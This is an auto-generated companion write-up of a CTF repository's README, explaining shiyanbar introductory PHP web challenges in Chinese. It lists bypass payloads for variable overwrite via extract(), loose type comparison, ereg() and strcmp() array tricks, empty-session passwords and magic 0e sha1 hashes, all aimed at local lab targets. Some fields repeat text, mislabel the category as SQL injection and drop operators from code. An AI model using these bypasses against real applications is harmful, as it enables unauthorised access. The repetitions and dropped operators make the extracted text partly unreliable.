# shiyanbar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2F8AC3569A628461`
> Repository: imagemlt/CTF_web_dockers
> Original path: shiyanbar/README.md
> Source: https://github.com/imagemlt/CTF_web_dockers/blob/55cf0bbd3e5f101993f851f333251fcaff5e3bfd/shiyanbar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF Web Dockers
**Difficulty:** 

## Description

实验吧入门题目详解 web1 web2 web3 web4 web5 web6 web7 web8 web9 web10 web11 web12 web14 web15 web16 web17

## Concept

实验吧入门题目详解 web1 web2 web3 web4 web5 web6 web7 web8 web9 web10 web11 web12 web14 web15 web16 web17

## Objective

Reproduce the documented solution for shiyanbar and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- web1
- web2
- web3
- web3 (command 2)

## Phases

### analysis: web1

此题目感觉意义不是很大，其实就是为了考察php的一种特殊路由方式。 例如访问: /index.php/test 其实访问的文件说index.php,最后test作为参数穿入index.php中。 在很多国内的CMS中，都是采用这种路由方式，例如 ear music。 最后获取到flag的URL是：

**Expected:** http://127.0.0.1/shiyanba/web1.php/web1.php

### analysis: web2

这个题目主要考察变量覆盖漏洞extract($_GET)导致变量覆盖， 然后通过变量覆盖漏洞覆盖$filename为一个不存在的文件名，然后穿入shiyan为空字符串就可以绕过了。

Documented artifact:
http://127.0.0.1/shiyanba/web2.php?shiyan=&filename=xxxx

### analysis: web3

此题目主要考察php的弱类型： 字符串“test”会转化为bool类型，变为true，所以两者相等。 所以此题目只需要穿入

Documented artifact:
php > var_dump(true=="test");
bool(true)

### analysis: web3 (command 2)

此题目主要考察php的弱类型： 字符串“test”会转化为bool类型，变为true，所以两者相等。 所以此题目只需要穿入

```php
array{
    "username"=>true,
    "passowrd"=>true
}
```

### analysis: web3 (command 3)

此题目主要考察php的弱类型： 字符串“test”会转化为bool类型，变为true，所以两者相等。 所以此题目只需要穿入

Documented artifact:
web3.php?info=a:2:{s:8:"username";b:1;s:8:"password";b:1;}

### analysis: web4

此题目主要考察函数ereg()的绕过方法。

```php
ereg ("^[a-zA-Z0-9]+$", $_GET['password']
```

### analysis: web4 (command 2)

此题目主要考察函数ereg()的绕过方法。

```php
strlen($_GET['password'])  9999999
```

### analysis: web4 (command 3)

此题目主要考察函数ereg()的绕过方法。

Documented artifact:
web4.php?password=<REDACTED_SECRET>

### analysis: web5

这个题目主要考察ctrcmp()函数。 当strcmp()函数参数是数组的时候,函数执行出错，返回NULL NULL和0做==比较的时候是True。 所以传入

```bash
/web5.php?a[]=
```

### analysis: web6

此题目考查SESSION和未定义变量引起的弱类型。 当把sessionid设置为空的时候,$_SESSION['password']是为定义的，所以password传入空字符串，就可以绕过了。

Documented artifact:
GET /shiyanba/web6.php?password= <REDACTED_SECRET>
Host: 127.0.0.1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.12; rv:54.0) Gecko/20100101 Firefox/54.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Connection: close
Upgrade-Insecure-Requests: 1

### analysis: web7

此题目有两种做法。 1. password和name都是数组，这样经过sha1()函数，两者都是NULL，就获取到了flag。

Documented artifact:
http://127.0.0.1/shiyanba/web7.php?name[]=1&password[]=3

### analysis: web7 (command 2)

此题目有两种做法。 1. password和name都是数组，这样经过sha1()函数，两者都是NULL，就获取到了flag。

Documented artifact:
sha1('aaroZmOk') =>0e66507019969427134894567494305185566735
sha1('aaK1STfY') =>0e76658526655756207688271159624026011393

## Source

- Repository: `imagemlt/CTF_web_dockers`
- Path: `shiyanbar/README.md`
- Commit: `55cf0bbd3e5f101993f851f333251fcaff5e3bfd`
- URL: https://github.com/imagemlt/CTF_web_dockers/blob/55cf0bbd3e5f101993f851f333251fcaff5e3bfd/shiyanbar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
